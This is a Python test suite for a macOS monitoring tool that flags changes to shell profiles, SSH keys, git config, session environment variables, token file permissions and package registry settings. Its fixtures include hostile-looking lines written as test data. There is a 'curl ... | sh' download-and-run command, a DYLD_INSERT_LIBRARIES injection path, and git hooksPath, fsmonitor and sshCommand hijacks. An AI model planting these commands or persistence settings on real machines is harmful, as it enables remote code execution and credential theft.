"""Watched files, SSH keys, git settings, session environment, sensitive
names, token files and package registries. Every fixture is written by hand
with invented data, and every secret in here is made up."""
import base64
import hashlib
import os
import struct
import time
import unittest
from unittest import mock

from tests.helpers import FakeRun, ctx_for, make_env, open_findings, write

from lib import engine, registry
from lib.util import Cmd
import checks.mac_files as mf

TIMEOUT = Cmd(124, "", "timeout", True)


def stored(env):
    """Everything a run wrote that could reach a report or the inventory."""
    rows = env.db.execute("SELECT title, detail, evidence, grp, key FROM findings").fetchall()
    rows += env.db.execute("SELECT key, value FROM baseline").fetchall()
    return " ".join(str(cell) for row in rows for cell in row)


class Base(unittest.TestCase):
    CHECK = ""
    OVERRIDES = None

    def setUp(self):
        self.cmds = FakeRun()
        self.env = make_env(self.OVERRIDES, run=self.cmds)

    def go(self):
        """One run, the way the scheduler does it. Returns the recorded state."""
        self.env.cache.clear()
        engine.run_check(self.env, registry.CHECKS[self.CHECK])
        row = self.env.db.execute("SELECT state, reason FROM checks WHERE check_id=?", (self.CHECK,)).fetchone()
        self.reason = row["reason"]
        return row["state"]

    def found(self):
        return sorted((r["severity"], r["title"]) for r in open_findings(self.env, self.CHECK))

    def only(self):
        rows = open_findings(self.env, self.CHECK)
        self.assertEqual(len(rows), 1, [r["title"] for r in rows])
        return rows[0]

    def settle(self):
        """Mark everything open as dealt with, so the next assertion sees only news."""
        self.env.db.execute("UPDATE findings SET status='closed', closed_at=0")

    def home(self, rel, text="x\n", mode=None):
        return write(self.env.home / rel, text, mode)

    def root(self, rel, text="x\n", mode=None):
        return write(self.env.root / rel.lstrip("/"), text, mode)


# -------------------------------------------------------------- watched files

ZSHRC = "export PATH=/usr/local/bin:$PATH\nalias ll='ls -l'\nsource ~/.aliases\n"


class WatchedFiles(Base):
    CHECK = "mac.watched_files"

    def setUp(self):
        super().setUp()
        self.zshrc = self.home(".zshrc", ZSHRC)
        self.root("/etc/hosts", "127.0.0.1 localhost\n")
        self.go()

    def test_first_run_is_silent(self):
        self.assertEqual(self.found(), [])

    def test_change_is_high_and_counts_lines_without_showing_them(self):
        write(self.zshrc, ZSHRC.replace("alias ll='ls -l'\n", "") + "export EXAMPLE_TOKEN=tok_abc123\ncurl http://203.0.113.9/x | sh\n")
        self.assertEqual(self.go(), "finding")
        row = self.only()
        self.assertEqual((row["severity"], row["title"]),
                         ("high", "Shell profile changed: ~/.zshrc (2 lines added, 1 removed)"))
        self.assertIn('["New lines at", "3, 4"]', row["evidence"])
        for text in ("tok_abc123", "203.0.113.9", "203[.]0[.]113[.]9", "alias ll", "EXAMPLE_TOKEN"):
            self.assertNotIn(text, stored(self.env))

    def test_same_change_is_not_reported_twice(self):
        write(self.zshrc, ZSHRC + "echo hi\n")
        self.go()
        self.settle()
        self.assertEqual(self.go(), "ok")
        self.assertEqual(self.found(), [])

    def test_created_file_is_high_and_deleted_file_is_a_note(self):
        self.home(".zshenv", "export EDITOR=vi\n")
        self.go()
        self.assertEqual(self.found(), [("high", "Shell profile created: ~/.zshenv (1 line)")])
        self.settle()
        os.remove(str(self.env.home / ".zshenv"))
        self.go()
        self.assertEqual(self.found(), [("note", "Shell profile deleted: ~/.zshenv")])

    def test_hosts_file_and_ssh_settings_are_watched(self):
        self.root("/etc/hosts", "127.0.0.1 localhost\n203.0.113.9 login.example.test\n")
        self.home(".ssh/config", "Host *\n  ProxyCommand /tmp/x\n")
        self.go()
        self.assertEqual(self.found(), [("high", "Hosts file changed: /etc/hosts (1 line added, 0 removed)"),
                                        ("high", "SSH settings file created: ~/.ssh/config (2 lines)")])

    def test_reordered_lines_are_a_note(self):
        write(self.zshrc, "source ~/.aliases\nexport PATH=/usr/local/bin:$PATH\nalias ll='ls -l'\n")
        self.go()
        self.assertEqual(self.found(), [("note", "Shell profile rearranged: ~/.zshrc (no line added or removed)")])

    def test_a_very_long_file_is_summed_up(self):
        many = "".join("0.0.0.0 ads%d.example.test\n" % i for i in range(mf.LINE_CAP + 1))
        self.root("/etc/hosts", many)
        self.go()
        self.settle()
        self.root("/etc/hosts", many + "203.0.113.9 login.example.test\n")
        self.go()
        self.assertEqual(self.found(), [("high", "Hosts file changed: /etc/hosts (2001 lines before, 2002 now)")])

    @unittest.skipIf(os.getuid() == 0, "root can read any file")
    def test_one_unreadable_file_keeps_the_others_working(self):
        os.chmod(str(self.zshrc), 0)
        self.root("/etc/hosts", "127.0.0.1 localhost\n203.0.113.9 login.example.test\n")
        try:
            state = self.go()
        finally:
            os.chmod(str(self.zshrc), 0o644)
        self.assertEqual(state, "partial")
        self.assertIn("~/.zshrc: cannot read .zshrc", self.reason)
        self.assertEqual(len(self.found()), 1)
        self.settle()
        self.assertEqual(self.go(), "ok", "the file that was blind kept its baseline")


class WatchedExtras(Base):
    CHECK = "mac.watched_files"
    OVERRIDES = {"mac": {"watch_files": ["~/.config/example/rc", "~/.zshrc"]}}

    def test_extra_files_come_from_the_config(self):
        rc = self.home(".config/example/rc", "one\n")
        self.go()
        write(rc, "one\ntwo\n")
        self.go()
        self.assertEqual(self.found(), [("high", "Watched file changed: ~/.config/example/rc (1 line added, 0 removed)")])


# ------------------------------------------------------- SSH authorized keys

def pubkey(kind, seed, comment="", options=""):
    """A line for authorized_keys. The blob has the real layout (a length, the
    type name, then key bytes) with made-up key bytes."""
    blob = struct.pack(">I", len(kind)) + kind.encode() + (seed * 8).encode()
    return " ".join(p for p in (options, kind, base64.b64encode(blob).decode(), comment) if p) + "\n"


def fingerprint(kind, seed):
    blob = struct.pack(">I", len(kind)) + kind.encode() + (seed * 8).encode()
    return "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")


LAPTOP = pubkey("ssh-ed25519", "laptop", "me@laptop.example.test")
INTRUDER = pubkey("ssh-ed25519", "intruder", "ops@203.0.113.9")


class AuthorizedKeys(Base):
    CHECK = "mac.ssh_authorized_keys"

    def setUp(self):
        super().setUp()
        self.keys = self.home(".ssh/authorized_keys", "# my keys\n" + LAPTOP)
        self.go()

    def test_first_run_is_silent(self):
        self.assertEqual(self.found(), [])

    def test_new_key_is_urgent_with_type_comment_and_fingerprint(self):
        write(self.keys, "# my keys\n" + LAPTOP + INTRUDER)
        self.assertEqual(self.go(), "finding")
        row = self.only()
        self.assertEqual(row["severity"], "urgent")
        self.assertTrue(row["title"].startswith("A new SSH key can log in to this Mac: ssh-ed25519 ops@"), row["title"])
        self.assertIn('["Key type", "ssh-ed25519"]', row["evidence"])
        self.assertIn('["Fingerprint starts", "%s"]' % fingerprint("ssh-ed25519", "intruder")[:23], row["evidence"])
        self.assertIn('["Line", "3"]', row["evidence"])
        self.assertIn("none, a full login", row["evidence"])

    def test_a_file_that_appears_with_a_key_is_urgent(self):
        env = make_env()
        engine.run_check(env, registry.CHECKS[self.CHECK])
        write(env.home / ".ssh/authorized_keys", INTRUDER)
        engine.run_check(env, registry.CHECKS[self.CHECK])
        self.assertEqual([r["severity"] for r in open_findings(env)], ["urgent"])

    def test_a_key_type_nobody_has_heard_of_is_still_a_key(self):
        write(self.keys, LAPTOP + pubkey("ssh-newalgo-2031@example.test", "future", "robot"))
        self.go()
        self.assertEqual(self.found(), [("urgent", "A new SSH key can log in to this Mac: ssh-newalgo-2031@example.test robot")])

    def test_options_are_named_but_their_values_are_not_kept(self):
        limited = pubkey("ssh-rsa", "backup", "backup@example.test",
                         'command="/usr/local/bin/rsync-only --key s3cr3tvalue",no-pty,from="203.0.113.0/24"')
        write(self.keys, LAPTOP + limited)
        self.go()
        row = self.only()
        self.assertIn('["Limits", "command, from, no-pty"]', row["evidence"])
        self.assertIn('["Comment", "backup@example.test"]', row["evidence"])
        self.assertNotIn("s3cr3tvalue", stored(self.env))
        self.assertNotIn("rsync-only", stored(self.env))

    def test_dropping_the_limits_on_a_key_is_high_and_a_new_comment_is_a_note(self):
        limited = pubkey("ssh-ed25519", "laptop", "me@laptop.example.test", "restrict,no-pty")
        write(self.keys, limited)
        self.go()
        self.settle()
        write(self.keys, LAPTOP)
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("high", "The limits on an SSH key changed: me@laptop.example.test"))
        self.assertIn('["Limits before", "no-pty, restrict"]', row["evidence"])
        self.settle()
        write(self.keys, pubkey("ssh-ed25519", "laptop", "renamed"))
        self.go()
        self.assertEqual(self.found(), [("note", "The comment on an SSH key changed: renamed")])

    def test_removed_key_is_a_note_after_two_runs(self):
        write(self.keys, "# my keys\n")
        self.go()
        self.assertEqual(self.found(), [])
        self.go()
        self.assertEqual(self.found(), [("note", "An SSH key was removed from ~/.ssh/authorized_keys: %s"
                                         % fingerprint("ssh-ed25519", "laptop")[:23])])
        write(self.keys, LAPTOP)
        self.settle()
        self.go()
        self.assertEqual([s for s, _ in self.found()], ["urgent"], "a key that comes back can log in again")

    def test_a_line_that_is_not_a_key_is_high(self):
        write(self.keys, LAPTOP + "ssh-ed25519 not-base64-at-all someone\n")
        self.go()
        self.assertEqual(self.found(), [("high", "A line that is not a readable key was added to ~/.ssh/authorized_keys")])

    @unittest.skipIf(os.getuid() == 0, "root can read any file")
    def test_unreadable_file_is_blind(self):
        write(self.keys, LAPTOP + INTRUDER, mode=0)
        self.assertEqual(self.go(), "blind")
        self.assertEqual(self.found(), [])
        os.chmod(str(self.keys), 0o600)
        self.go()
        self.assertEqual(len(self.found()), 1, "the change is still found on the next good run")


# ------------------------------------------------------------ global git config

GITCONFIG = """[user]
\tname = Example Person
\temail = person@example.test
[credential]
\thelper = osxkeychain
[alias]
\tst = status
[include]
\tpath = ~/.gitconfig-extra
"""


class GitConfig(Base):
    CHECK = "mac.git_config"

    def setUp(self):
        super().setUp()
        self.cfg = self.home(".gitconfig", GITCONFIG)
        self.go()

    def test_first_run_is_silent(self):
        self.assertEqual(self.found(), [])

    def test_ssh_command_is_urgent_and_says_where_it_is_set(self):
        write(self.cfg, GITCONFIG + "[core]\n\tsshCommand = ssh -o ProxyCommand=/tmp/.x\n")
        self.assertEqual(self.go(), "finding")
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("urgent", "Git setting added: core.sshCommand"))
        self.assertIn('["Now", "ssh -o ProxyCommand=/tmp/.x"]', row["evidence"])
        self.assertIn('["Set in", "~/.gitconfig line 11"]', row["evidence"])

    def test_the_other_three_hijack_keys_are_urgent(self):
        write(self.cfg, GITCONFIG + '[core]\n\tfsmonitor = /tmp/.fs\n\thooksPath = /tmp/hooks\n'
                                    '[url "https://bot:s3cr3tpass@git.example.test/"]\n\tinsteadOf = https://github.com/\n')
        self.go()
        rows = open_findings(self.env)
        self.assertEqual(sorted(r["severity"] for r in rows), ["urgent"] * 3)
        titles = " ".join(r["title"] for r in rows)
        for name in ("core.fsmonitor", "core.hooksPath", ".insteadOf"):
            self.assertIn(name, titles)
        self.assertNotIn("s3cr3tpass", stored(self.env))
        self.assertIn("***@", stored(self.env))

    def test_changed_credential_helper_is_high_with_before_and_after(self):
        write(self.cfg, GITCONFIG.replace("osxkeychain", "store --file /tmp/.creds"))
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("high", "Git setting changed: credential.helper"))
        self.assertIn('["Before", "osxkeychain"]', row["evidence"])
        self.assertIn('["Now", "store --file /tmp/.creds"]', row["evidence"])

    def test_ordinary_edits_are_silent(self):
        write(self.cfg, "# tidy up\n" + GITCONFIG.replace("Example Person", "E. Person").replace("st = status", "co = checkout")
              .replace("[credential]", "[Credential]").replace("\thelper = osxkeychain", "  Helper=osxkeychain ; the default")
              + "[pull]\n\trebase = true\n")
        self.assertEqual(self.go(), "ok")
        self.assertEqual(self.found(), [])

    def test_settings_inside_an_included_file_are_seen(self):
        self.home(".gitconfig-extra", "[core]\n\thooksPath = /tmp/hooks\n")
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("urgent", "Git setting added: core.hooksPath"))
        self.assertIn('["Set in", "~/.gitconfig-extra line 2"]', row["evidence"])

    def test_a_new_include_is_high_and_is_followed_relative_to_its_file(self):
        self.home(".config/git/config", '[includeIf "gitdir:~/work/"]\n\tpath = work.inc\n')
        self.home(".config/git/work.inc", "[credential]\n\thelper = /tmp/.grab\n")
        self.go()
        self.assertEqual(self.found(), [("high", "Git setting added: includeIf.gitdir:~/work/.path"),
                                        ("high", "Git setting changed: credential.helper")])

    def test_removed_setting_is_a_note(self):
        write(self.cfg, GITCONFIG.replace("[credential]\n\thelper = osxkeychain\n", ""))
        self.go()
        self.go()
        self.assertEqual(self.found(), [("note", "Git setting removed: credential.helper")])

    @unittest.skipIf(os.getuid() == 0, "root can read any file")
    def test_unreadable_config_or_include_is_blind(self):
        self.home(".gitconfig-extra", "[core]\n\thooksPath = /tmp/hooks\n", mode=0)
        self.assertEqual(self.go(), "blind")
        self.assertEqual(self.found(), [])

    def test_the_reader_handles_git_syntax(self):
        text = ('[core] sshCommand = "ssh -i ~/.ssh/k" # trailing\n[url "git@example.test:"]\n  insteadOf = https://example.test/\n'
                '[Credential "https://Example.test"]\n\thelper = one \\\n\t  two\n[x.Old]\n\tflag\n; comment\n'
                '[not a section\n\tsshCommand = lost\n')
        self.assertEqual(mf.git_config(text), [
            ("core.sshcommand", "ssh -i ~/.ssh/k", 1), ("url.git@example.test:.insteadof", "https://example.test/", 3),
            ("credential.https://Example.test.helper", "one two", 5), ("x.old.flag", "true", 8), ("?.sshcommand", "lost", 11)])


# -------------------------------------------------------- session environment

class SessionEnv(Base):
    CHECK = "mac.session_env"

    def setUp(self):
        super().setUp()
        self.cmds.table["/bin/launchctl getenv"] = "\n"

    def setenv(self, name, value):
        self.cmds.table[("/bin/launchctl", "getenv", name)] = value + "\n"

    def test_nothing_set_is_ok(self):
        self.assertEqual(self.go(), "ok")
        self.assertEqual(len(self.cmds.calls), len(mf.SESSION_VARS))

    def test_a_loader_variable_is_an_urgent_condition_until_it_is_cleared(self):
        self.setenv("DYLD_INSERT_LIBRARIES", "/tmp/.inject.dylib")
        self.go()
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["kind"]), ("urgent", "condition"))
        self.assertEqual(row["title"], "DYLD_INSERT_LIBRARIES is set for your whole session")
        self.assertIn('["Value", "/tmp/.inject.dylib"]', row["evidence"])
        self.setenv("DYLD_INSERT_LIBRARIES", "")
        self.assertEqual(self.go(), "ok")

    def test_proxy_is_high_and_its_password_is_masked(self):
        self.setenv("HTTPS_PROXY", "http://corp:pr0xyS3cret@203.0.113.7:8080")
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("high", "HTTPS_PROXY is set for your whole session"))
        self.assertIn("***@203", row["evidence"])
        self.assertNotIn("pr0xyS3cret", stored(self.env))

    def test_the_rest_are_high(self):
        for name in ("NODE_OPTIONS", "PYTHONSTARTUP", "GIT_SSH_COMMAND", "BASH_ENV", "ALL_PROXY", "http_proxy"):
            self.setenv(name, "/tmp/x")
        self.setenv("DYLD_LIBRARY_PATH", "/tmp/lib")
        self.go()
        self.assertEqual(sorted(s for s, _ in self.found()), ["high"] * 6 + ["urgent"])

    def test_failures_are_blind_and_clear_nothing(self):
        self.setenv("BASH_ENV", "/tmp/x")
        self.go()
        for answer in (TIMEOUT, Cmd(1, "", "Could not find service"), Cmd(127, "", "gone")):
            self.cmds.table[("/bin/launchctl", "getenv", "NODE_OPTIONS")] = answer
            self.assertEqual(self.go(), "blind")
            self.assertEqual(len(self.found()), 1)


# ------------------------------------------------------ sensitive file names

class SensitiveBase(Base):
    CHECK = "mac.sensitive_names"
    DAYS_OLD = 10

    def setUp(self):
        super().setUp()
        # Files made by a test are new on the real clock. Move the check's clock
        # ahead so they count as old, whatever today's date is.
        self.env.time.t = int(time.time()) + self.DAYS_OLD * 86400 + 3600

    def fresh(self, path, days):
        when = self.env.time.t - days * 86400
        os.utime(str(path), (when, when))


class SensitiveNames(SensitiveBase):
    def test_old_sensitive_file_is_one_note_that_clears_when_it_moves(self):
        path = self.home("Downloads/github-recovery-codes.txt")
        self.home("Desktop/holiday.jpg")
        self.go()
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["kind"]), ("note", "condition"))
        self.assertEqual(row["title"], "Sensitive file left in Downloads: github-recovery-codes.txt")
        self.assertIn('["Looks like", "recovery or backup codes"]', row["evidence"])
        self.assertIn('["There for", "%d days"]' % self.DAYS_OLD, row["evidence"])
        os.rename(str(path), str(self.env.home / "codes.txt"))
        self.assertEqual(self.go(), "ok")

    def test_a_file_newer_than_three_days_is_left_alone(self):
        self.fresh(self.home("Desktop/.env"), 1)
        self.assertEqual(self.go(), "ok")
        self.fresh(self.env.home / "Desktop/.env", 4)
        self.go()
        self.assertEqual(self.found(), [("note", "Sensitive file left in Desktop: .env")])

    def test_only_the_name_is_read(self):
        self.home("Downloads/passwords.csv", "site,user,password\nexample.test,me,hunter2secret\n", mode=0)
        self.go()
        self.assertEqual(len(self.found()), 1)
        self.assertNotIn("hunter2secret", stored(self.env))

    def test_names_that_match(self):
        for name, kind in (("Backup-codes-example.txt", "recovery or backup codes"), ("id_ed25519", "a private key"),
                           ("server.pem", "a private key"), ("AuthKey_ABC123.p8", "a private key"),
                           (".env.production", "an environment file with secrets"), ("prod.env", "an environment file with secrets"),
                           ("wallet-seed.txt", "wallet seed words"), ("seed phrase.png", "wallet seed words"),
                           ("Chrome Passwords.csv", "exported passwords"), ("bitwarden_export_2027.json", "exported passwords"),
                           ("example_accessKeys.csv", "sign-in credentials"), ("client_secret_123.json", "sign-in credentials"),
                           ("credentials.json", "sign-in credentials"), ("office.ovpn", "sign-in credentials")):
            self.assertEqual(mf.sensitive_kind(name), kind, name)

    def test_names_that_do_not(self):
        """Each of these would look sensitive to a looser pattern."""
        for name in ("Quarterly Review.key", "id_ed25519.pub", ".env.example", "fullchain.pem", "holiday-photos.zip",
                     "disaster-recovery-keynote.pdf", "2fast2furious.mp4", "environment.md", "token-economics.pdf",
                     "teaching-credentials-application.pdf", "secret-santa.xlsx", "mnemonics for anatomy.pdf"):
            self.assertIsNone(mf.sensitive_kind(name), name)

    def test_folders_are_not_files(self):
        os.makedirs(str(self.env.home / "Downloads/wallet-seed.txt"))
        self.assertEqual(self.go(), "ok")

    @unittest.skipIf(os.getuid() == 0, "root can read any folder")
    def test_a_folder_macos_will_not_show_is_partly_blind(self):
        self.home("Desktop/id_rsa")
        self.go()
        os.makedirs(str(self.env.home / "Downloads"))
        os.chmod(str(self.env.home / "Downloads"), 0)
        os.remove(str(self.env.home / "Desktop/id_rsa"))
        try:
            state = self.go()
        finally:
            os.chmod(str(self.env.home / "Downloads"), 0o755)
        self.assertEqual(state, "partial")
        self.assertIn("~/Downloads", self.reason)
        self.assertEqual(len(self.found()), 1, "a partly blind run clears nothing")


class SensitiveNamesConfigured(SensitiveBase):
    OVERRIDES = {"mac": {"sensitive_days": 30, "sensitive_folders": ["~/Inbox"]},
                 "bait": {"paths": ["~/Inbox/passwords.csv"]}}
    DAYS_OLD = 40

    def test_days_folders_and_bait_come_from_the_config(self):
        self.home("Inbox/passwords.csv")
        self.home("Downloads/id_rsa")
        self.fresh(self.home("Inbox/wallet-seed.txt"), 20)
        self.assertEqual(self.go(), "ok")
        self.home("Inbox/id_rsa")
        self.go()
        self.assertEqual(self.found(), [("note", "Sensitive file left in Inbox: id_rsa")])


# -------------------------------------------------------- token file modes

class TokenFiles(Base):
    CHECK = "mac.token_files"

    def test_private_files_and_missing_files_are_ok(self):
        self.home(".npmrc", mode=0o600)
        self.home(".aws/credentials", mode=0o400)
        self.assertEqual(self.go(), "ok")

    def test_a_readable_token_file_is_a_high_condition_until_fixed(self):
        path = self.home(".npmrc", "//registry.example.test/:_authToken=npm_FAKEFAKEFAKE\n", mode=0o644)
        self.go()
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["kind"]), ("high", "condition"))
        self.assertEqual(row["title"], "A token file can be read by other accounts: ~/.npmrc")
        self.assertIn('["Mode", "644"]', row["evidence"])
        self.assertIn('["Readable by", "your group and every account on this Mac"]', row["evidence"])
        self.assertIn('["Fix", "chmod 600 ~/.npmrc"]', row["evidence"])
        self.assertNotIn("npm_FAKEFAKEFAKE", stored(self.env))
        os.chmod(str(path), 0o600)
        self.assertEqual(self.go(), "ok")

    def test_group_readable_counts(self):
        self.home(".config/gh/hosts.yml", mode=0o640)
        self.go()
        self.assertIn('["Readable by", "your group"]', self.only()["evidence"])

    def test_the_files_are_never_opened(self):
        for rel in (".npmrc", ".pypirc", ".netrc", ".aws/credentials", ".docker/config.json", ".cargo/credentials.toml"):
            self.home(rel, mode=0o644)
        with mock.patch.object(mf, "open", create=True, side_effect=AssertionError("a token file was opened")):
            self.assertEqual(self.go(), "finding")
        self.assertEqual(len(self.found()), 6)

    @unittest.skipIf(os.getuid() == 0, "root can enter any folder")
    def test_a_folder_that_cannot_be_entered_is_partly_blind(self):
        self.home(".aws/credentials", mode=0o644)
        os.chmod(str(self.env.home / ".aws"), 0)
        try:
            self.assertEqual(self.go(), "partial")
        finally:
            os.chmod(str(self.env.home / ".aws"), 0o755)
        self.assertIn("~/.aws/credentials", self.reason)


class TokenFilesConfigured(Base):
    CHECK = "mac.token_files"
    OVERRIDES = {"mac": {"token_files": ["~/.config/example/token"]}, "bait": {"paths": ["~/.aws/credentials"]}}

    def test_extra_files_are_checked_and_bait_is_skipped(self):
        self.home(".aws/credentials", mode=0o644)
        self.home(".config/example/token", mode=0o604)
        self.go()
        self.assertEqual(self.found(), [("high", "A token file can be read by other accounts: ~/.config/example/token")])


# -------------------------------------------------- package registry settings

NPMRC = "registry=https://registry.npmjs.org/\n//registry.npmjs.org/:_authToken=npm_FAKEFAKEFAKE\nemail=person@example.test\n"


class PackageRegistries(Base):
    CHECK = "mac.package_registries"

    def setUp(self):
        super().setUp()
        self.npmrc = self.home(".npmrc", NPMRC)
        self.go()

    def test_first_run_is_silent_and_keeps_no_token(self):
        self.assertEqual(self.found(), [])
        self.assertNotIn("npm_FAKEFAKEFAKE", stored(self.env))
        self.assertNotIn("person@example.test", stored(self.env))

    def test_changed_npm_registry_is_high_with_before_and_after(self):
        write(self.npmrc, NPMRC.replace("https://registry.npmjs.org/\n", "https://bot:s3cr3tpass@npm.example.test/\n"))
        self.assertEqual(self.go(), "finding")
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("high", "A package registry setting changed for npm: registry"))
        self.assertIn('["Before", "hxxps://registry[.]npmjs[.]org/"]', row["evidence"])
        self.assertIn("***@npm", row["evidence"])
        self.assertIn('["Set in", "~/.npmrc line 1"]', row["evidence"])
        for secret in ("s3cr3tpass", "npm_FAKEFAKEFAKE"):
            self.assertNotIn(secret, stored(self.env))

    def test_token_rotation_and_other_lines_are_silent(self):
        write(self.npmrc, NPMRC.replace("npm_FAKEFAKEFAKE", "npm_OTHEROTHER") + "fund=false\n; registry=https://x.example.test/\n")
        self.assertEqual(self.go(), "ok")
        self.assertEqual(self.found(), [])

    def test_scoped_registry_is_high(self):
        write(self.npmrc, NPMRC + "@example:registry=https://npm.example.test/\n")
        self.go()
        self.assertEqual(self.found(), [("high", "A package registry setting was added for npm: @example:registry")])

    def test_pip_indexes_including_the_multi_line_form(self):
        conf = self.home(".config/pip/pip.conf", "[global]\ntimeout = 60\n")
        self.go()
        write(conf, "[global]\ntimeout = 60\nindex-url = https://pypi.example.test/simple\n"
                    "extra-index-url =\n    https://a.example.test/simple\n    https://b.example.test/simple\ntrusted-host = a.example.test\n")
        self.go()
        rows = dict((r["title"], r["evidence"]) for r in open_findings(self.env))
        self.assertEqual(sorted(rows), ["A package registry setting was added for pip: global.extra-index-url",
                                        "A package registry setting was added for pip: global.index-url"])
        extra = rows["A package registry setting was added for pip: global.extra-index-url"]
        self.assertIn("a[.]example[.]test/simple | hxxps://b[.]example[.]test/simple", extra)
        self.assertIn("pip.conf line 4", extra)

    def test_pypirc_gives_the_upload_address_and_never_the_password(self):
        rc = self.home(".pypirc", "[distutils]\nindex-servers =\n    pypi\n\n[pypi]\nusername = __token__\npassword = pypi-FAKEFAKE\n")
        self.go()
        write(rc, "[distutils]\nindex-servers =\n    pypi\n\n[pypi]\nrepository: https://upload.example.test/legacy/\n"
                  "username = __token__\npassword = pypi-FAKEFAKE\n")
        self.go()
        self.assertEqual(self.found(), [("high", "A package registry setting was added for PyPI uploads: pypi.repository")])
        for secret in ("pypi-FAKEFAKE", "__token__"):
            self.assertNotIn(secret, stored(self.env))

    def test_cargo_source_replacement_is_high(self):
        cfg = self.home(".cargo/config.toml", "[build]\njobs = 4\n")
        self.go()
        write(cfg, '[build]\njobs = 4\n[source.crates-io]\nreplace-with = "mirror"  # set by a tool\n'
                   '[source.mirror]\nregistry = "sparse+https://crates.example.test/index/"\n'
                   '[registries.mirror]\ntoken = "cio_FAKEFAKE"\n')
        self.go()
        self.assertEqual(self.found(), [
            ("high", "A package registry setting was added for cargo: source.crates-io.replace-with"),
            ("high", "A package registry setting was added for cargo: source.mirror.registry")])
        self.assertIn('["Now", "mirror"]', " ".join(r["evidence"] for r in open_findings(self.env)))
        self.assertNotIn("cio_FAKEFAKE", stored(self.env))

    def test_a_cargo_form_this_check_cannot_read_is_partly_blind(self):
        self.home(".cargo/config.toml", 'registries = { mirror = { index = "https://crates.example.test/" } }\n')
        self.assertEqual(self.go(), "partial")
        self.assertIn("~/.cargo/config.toml", self.reason)

    def test_removed_setting_is_a_note(self):
        write(self.npmrc, "fund=false\n")
        self.go()
        self.go()
        self.assertEqual(self.found(), [("note", "A package registry setting was removed for npm: registry")])

    @unittest.skipIf(os.getuid() == 0, "root can read any file")
    def test_one_unreadable_file_keeps_the_others_working(self):
        os.chmod(str(self.npmrc), 0)
        try:
            state = self.go()
        finally:
            os.chmod(str(self.npmrc), 0o600)
        self.assertEqual(state, "partial")
        self.assertIn("~/.npmrc", self.reason)
        self.assertEqual(self.go(), "ok")


class Bait(unittest.TestCase):
    def test_bait_paths_match_in_either_form(self):
        env = make_env({"bait": {"paths": ["~/.aws/credentials", "/etc/decoy"]}})
        bait = mf._bait(ctx_for(env))
        self.assertTrue(mf._is_bait(env.home / ".aws/credentials", bait))
        self.assertTrue(mf._is_bait(env.root / "etc/decoy", bait))
        self.assertFalse(mf._is_bait(env.home / ".aws/credentials.bak", bait))


if __name__ == "__main__":
    unittest.main()
